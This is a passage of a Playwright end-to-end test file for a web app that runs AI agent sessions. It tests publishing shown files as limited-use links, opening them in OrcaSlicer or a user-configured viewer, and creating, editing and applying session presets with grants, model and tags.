    await page.request.post('/_mock/quotas', { data: [] });
    await answers([]);
    await page.request.delete(`/api/v1/credentials/${login.id}`);
  }
});

test("a shown model opens in a slicer from its card at a link of its own, which leaves the file's public link alone", async ({ page }) => {
  const id = await createSession(page, 'Show: out/part.3mf');
  const card = page.getByTestId('shown-card');
  await expect(card.getByTestId('shown-open-in')).toHaveText(['Open in OrcaSlicer']);
  // Its public link, published first, is what the card keeps offering.
  await card.getByTestId('shown-publish').click();
  await page.getByRole('dialog').getByRole('button', { name: 'Publish', exact: true }).click();
  await expect(card.getByTestId('shown-publish')).toHaveText('Publish again');
  // A view limit is set on it with its expiry kept, at the same link.
  await card.getByTestId('shown-publish').click();
  await page.getByTestId('publish-dialog').getByTestId('publish-views').selectOption('5');
  await expect(page.getByTestId('publish-views-warning')).toBeVisible();
  await page.getByRole('dialog').getByRole('button', { name: 'Publish again', exact: true }).click();
  await expect(card.getByTestId('shown-publication-views')).toHaveText('5 views left');
  const before: { publication?: { id: string } }[] = await (await page.request.get(`/api/v1/sessions/${id}/shown`)).json();

  // The app's own scheme goes to the operating system; the page stays.
  await card.getByTestId('shown-open-in').first().click();
  await expect(card.getByTestId('shown-opened-in')).toContainText('Sent to OrcaSlicer with a link that works once');
  await expect(card.getByTestId('shown-opened-in')).toContainText('set in its preferences');
  const list: { id: string; handler?: string; views_left?: number; expires_at?: string; url: string }[] = await (
    await page.request.get('/api/v1/publications')
  ).json();
  const opened = list.find((p) => p.handler === 'OrcaSlicer');
  expect(opened?.views_left).toBe(1);
  expect(Date.parse(opened!.expires_at!)).toBeLessThan(Date.now() + 15 * 60_000);
  const after: { publication?: { id: string } }[] = await (await page.request.get(`/api/v1/sessions/${id}/shown`)).json();
  expect(after[0].publication?.id).toBe(before[0].publication?.id);
  expect(opened?.id).not.toBe(before[0].publication?.id);
  // The URL handed to the app is OrcaSlicer's, with the new link in it; the card keeps it to try again.
  const sent = `orcaslicer://open?file=${encodeURIComponent(new URL(opened!.url, page.url()).href)}`;
  await expect(card.getByTestId('shown-open-again')).toHaveAttribute('href', sent);

  // Settings lists it apart from the shared links.
  await page.goto('/settings');
  // The mock runtime is shared with other tests, which publish files of their own.
  await expect(page.getByTestId('publication').filter({ hasText: 'part.3mf' })).toHaveCount(1);
  await expect(page.getByTestId('publication-opened').filter({ hasText: 'part.3mf' })).toContainText('part.3mf in OrcaSlicer');
});

test("an app the owner adds in Settings opens a matching shown file in a new tab, with the file's link in its URL", async ({ page }) => {
  await page.goto('/settings');
  const section = page.getByTestId('open-handlers');
  await expect(section.getByTestId('open-handler')).toHaveCount(1);
  const form = section.getByTestId('open-handler-form');
  await form.getByLabel('App name').fill('Viewer');
  await form.getByLabel('File extensions or types').fill('txt, .md');
  await form.getByLabel('URL that opens a file').fill('https://viewer.example/open#{url}');
  await form.getByRole('button', { name: 'Add app' }).click();
  await expect(section.getByTestId('open-handler')).toHaveCount(2);
  await expect(section.getByTestId('open-handler').last()).toContainText('Viewer for txt, md');

  await page.context().route('https://viewer.example/**', (route) => route.fulfill({ contentType: 'text/html', body: '<p>viewer</p>' }));
  await createSession(page, 'Show: out/notes.txt, out/part.3mf');
  const notes = page.getByTestId('shown-card').filter({ hasText: 'notes.txt' });
  await expect(notes.getByTestId('shown-open-in')).toHaveText(['Open in Viewer']);
  await expect(page.getByTestId('shown-card').filter({ hasText: 'part.3mf' }).getByTestId('shown-open-in')).toHaveCount(1);
  const popup = page.waitForEvent('popup');
  await notes.getByTestId('shown-open-in').click();
  const tab = await popup;
  await tab.waitForURL(/^https:\/\/viewer\.example\/open#/);
  const link = decodeURIComponent(new URL(tab.url()).hash.slice(1));
  expect(link).toMatch(/^http:\/\/[^/]+\/public\/[0-9a-f]+\/notes\.txt$/);
  await expect(notes.getByTestId('shown-opened-in')).toContainText('Sent to Viewer');

  // Removed, it's gone from the cards too once they load the list again.
  await page.goto('/settings');
  await section.getByRole('button', { name: 'Remove Viewer' }).click();
  await expect(section.getByTestId('open-handler')).toHaveCount(1);
});

test("a limited link that ended since the card read it isn't copied: the card says so and offers Publish", async ({ page }) => {
  const id = await createSession(page, 'Show: out/once.txt');
  const card = page.getByTestId('shown-card');
  await card.getByTestId('shown-publish').click();
  await page.getByTestId('publish-dialog').getByTestId('publish-views').selectOption('1');
  await page.getByRole('dialog').getByRole('button', { name: 'Publish', exact: true }).click();
  await expect(card.getByTestId('shown-publication-views')).toHaveText('1 view left');
  // Its last view revokes it at the runtime, which the card doesn't hear of; the mock serves no links, so a revoke
  // stands in. The card that just published it checks before copying it again.
  const live = async () =>
    ((await (await page.request.get(`/api/v1/sessions/${id}/shown`)).json()) as { publication?: { id: string } }[])[0].publication!.id;
  await page.request.delete(`/api/v1/publications/${await live()}`);
  await card.getByTestId('published-link-copy').click();
  await expect(card.getByTestId('shown-publish-error')).toContainText('used up or ended');
  await expect(card.getByTestId('published-link')).toHaveCount(0);
  await expect(card.getByTestId('shown-publish')).toHaveText('Publish');

  // Published again and read afresh, the card's own Copy public link checks the same way.
  await card.getByTestId('shown-publish').click();
  await page.getByTestId('publish-dialog').getByTestId('publish-views').selectOption('1');
  await page.getByRole('dialog').getByRole('button', { name: 'Publish', exact: true }).click();
  await expect(card.getByTestId('shown-publication-views')).toHaveText('1 view left');
  await page.reload();
  await expect(card.getByTestId('shown-copy-link')).toBeVisible();
  await page.request.delete(`/api/v1/publications/${await live()}`);
  await card.getByTestId('shown-copy-link').click();
  await expect(card.getByTestId('shown-publish-error')).toContainText('used up or ended');
  await expect(card.getByTestId('shown-copy-link')).toHaveCount(0);
  await expect(card.getByTestId('shown-publish')).toHaveText('Publish');
});

test('a preset fills the new-session page, which starts the session with its grants, model and tags', async ({ page }) => {
  const name = `Triage ${Date.now()}`;
  const tag = `triage-${Date.now()}`;
  const created = await page.request.post('/api/v1/presets', {
    data: {
      name,
      model: 'claude-opus-preset',
      grants: [{ capability: 'repo', params: { repo: 'bo0tzz/sloppod' } }, { capability: 'web:read' }],
      tags: [tag],
      template: 'Triage {text}',
    },
  });
  expect(created.status()).toBe(201);
  const preset = await created.json();
  try {
    await openNewSession(page);
    const box = page.getByRole('textbox', { name: 'Prompt' });
    // What was written before picking it goes where the template says.
    await box.fill('https://github.com/immich-app/immich/discussions/1');
    await page.getByTestId('new-presets').getByRole('button', { name, exact: true }).click();
    await expect(box).toHaveValue('Triage https://github.com/immich-app/immich/discussions/1');
    await expect(page.getByTestId('new-preset')).toContainText(name);
    const card = page.getByTestId('starting-card');
    await expect(card.getByTestId('starting-repo').getByRole('combobox', { name: 'Repository' })).toHaveValue('bo0tzz/sloppod');
    await expect(card.getByTestId('capability-web:read').getByRole('checkbox')).toBeChecked();
    await expect(card.getByTestId('capability-packages').getByRole('checkbox')).not.toBeChecked();
    await expect(card.getByTestId('starting-tags')).toHaveValue(tag);

    // It's still the user's to change before starting.
    await card.getByTestId('capability-packages').getByRole('checkbox').click();
    const sent = page.waitForRequest((request) => request.method() === 'POST' && new URL(request.url()).pathname === '/api/v1/sessions');
    await box.press('Enter');
    const body = (await sent).postDataJSON();
    expect(body.model).toBe('claude-opus-preset');
    expect(body.tags).toEqual([tag]);
    expect(body.grants).toEqual([
      { capability: 'repo', params: { repo: 'bo0tzz/sloppod' } },
      { capability: 'web:read' },
      { capability: 'packages' },
    ]);
    await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
    const id = new URL(page.url()).pathname.split('/').at(-1);
    const session = await (await page.request.get(`/api/v1/sessions/${id}`)).json();
    expect(session.tags.map((t: { name: string }) => t.name)).toContain(tag);
  } finally {
    await page.request.delete(`/api/v1/presets/${preset.id}`);
  }
});

test('the new-session page saves what it shows as a preset, and updates the one it was filled from', async ({ page }) => {
  const name = `Review ${Date.now()}`;
  await openNewSession(page);
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Review the open pull requests in bo0tzz/sloppod');
  const card = page.getByTestId('starting-card');
  await expect(card.getByTestId('starting-repo').getByRole('combobox', { name: 'Repository' })).toHaveValue('bo0tzz/sloppod');
  await page.getByTestId('save-preset').click();
  const form = page.getByTestId('preset-form');
  // The grants come first, as the user reads them.
  await expect(form.getByTestId('preset-grants')).toContainText('bo0tzz/sloppod, as the GitHub App');
  await expect(form.getByTestId('preset-template')).toHaveValue('Review the open pull requests in bo0tzz/sloppod');
  await form.getByTestId('preset-name').fill(name);
  await form.getByTestId('preset-template').fill('Review {text}');
  await page.getByRole('button', { name: 'Save', exact: true }).click();
  await expect(form).toHaveCount(0);
  await expect(page.getByTestId('new-preset')).toContainText(name);
  let saved = (await (await page.request.get('/api/v1/presets')).json()).find((p: { name: string }) => p.name === name);
  try {
    expect(saved.template).toBe('Review {text}');
    expect(saved.grants[0]).toEqual({ capability: 'repo', params: { repo: 'bo0tzz/sloppod' } });

    // Saved again from the page it fills, it's updated in place, its template kept rather than the filled message.
    await expect(card.getByTestId('capability-packages').getByRole('checkbox')).toBeChecked();
    await card.getByTestId('capability-packages').getByRole('checkbox').click();
    await expect(card.getByTestId('capability-packages').getByRole('checkbox')).not.toBeChecked();
    await page.getByTestId('save-preset').click();
    await expect(form.getByTestId('preset-name')).toHaveValue(name);
    await expect(form.getByTestId('preset-template')).toHaveValue('Review {text}');
    await page.getByRole('button', { name: 'Update', exact: true }).click();
    await expect(form).toHaveCount(0);
    const list = (await (await page.request.get('/api/v1/presets')).json()).filter((p: { name: string }) => p.name === name);
    expect(list).toHaveLength(1);
    saved = list[0];
    expect(saved.template).toBe('Review {text}');
    expect(saved.grants.some((g: { capability: string }) => g.capability === 'packages')).toBe(false);
  } finally {
    await page.request.delete(`/api/v1/presets/${saved.id}`);
  }
});

test('Settings lists presets, and edits and deletes them', async ({ page }) => {
  const name = `Settings preset ${Date.now()}`;
  const preset = await (
    await page.request.post('/api/v1/presets', {
      data: { name, grants: [{ capability: 'web:read' }], template: 'Look at {text}' },
    })
  ).json();
  await page.goto('/settings');
  const section = page.getByTestId('presets');
  const row = section.getByTestId('preset').filter({ hasText: name });
  await expect(row).toContainText('1 grant');
  await row.getByRole('button', { name: `Edit ${name}` }).click();
  const form = page.getByTestId('preset-form');
  await expect(form.getByTestId('preset-grants')).toContainText('web:read');
  await form.getByTestId('preset-tags').fill('one, two, One');
  await page.getByRole('button', { name: 'Update', exact: true }).click();
  await expect(form).toHaveCount(0);
  await expect(row).toContainText('tagged one, two');
  const edited = await (await page.request.get(`/api/v1/presets/${preset.id}`)).json();
  expect(edited.tags).toEqual(['one', 'two']);
  expect(edited.grants).toEqual([{ capability: 'web:read' }]);
  await row.getByRole('button', { name: `Delete ${name}` }).click();
  await expect(row).toHaveCount(0);
  expect((await page.request.get(`/api/v1/presets/${preset.id}`)).status()).toBe(404);
});

test("a draft written before picking a preset stays the user's draft, with the preset's message around it", async ({ page }) => {
  const name = `Draft ${Date.now()}`;
  const preset = await (await page.request.post('/api/v1/presets', { data: { name, template: 'Look into {text}' } })).json();
  try {
    await openNewSession(page);
    const box = page.getByRole('textbox', { name: 'Prompt' });
    await box.fill('the $$ in deploy.sh');
    await page.getByTestId('new-presets').getByRole('button', { name, exact: true }).click();
    await expect(box).toHaveValue('Look into the $$ in deploy.sh');
    await page.goto('/settings');
    await page.goto('/new');
    await expect(page.getByRole('textbox', { name: 'Prompt' })).toHaveValue('Look into the $$ in deploy.sh');
  } finally {
    await page.request.delete(`/api/v1/presets/${preset.id}`);
  }
});

test("a preset's grant that's no longer available still shows, so the user can drop it before starting", async ({ page }) => {
  const name = `Gone ${Date.now()}`;
  const preset = await (
    await page.request.post('/api/v1/presets', { data: { name, grants: [{ capability: 'web:read' }, { capability: 'long-gone-server' }] } })
  ).json();
  try {
    await openNewSession(page);
    await page.getByTestId('new-presets').getByRole('button', { name, exact: true }).click();
    const card = page.getByTestId('starting-card');
    const gone = card.getByTestId('capability-long-gone-server');
    await expect(gone.getByRole('checkbox')).toBeChecked();
    await expect(gone).toContainText('Not available any more');
    await gone.getByRole('checkbox').click();
    const box = page.getByRole('textbox', { name: 'Prompt' });
    await box.fill('Look around');
    const sent = page.waitForRequest((request) => request.method() === 'POST' && new URL(request.url()).pathname === '/api/v1/sessions');
    await box.press('Enter');
    expect((await sent).postDataJSON().grants).toEqual([{ capability: 'web:read' }]);
  } finally {
    await page.request.delete(`/api/v1/presets/${preset.id}`);
  }
});
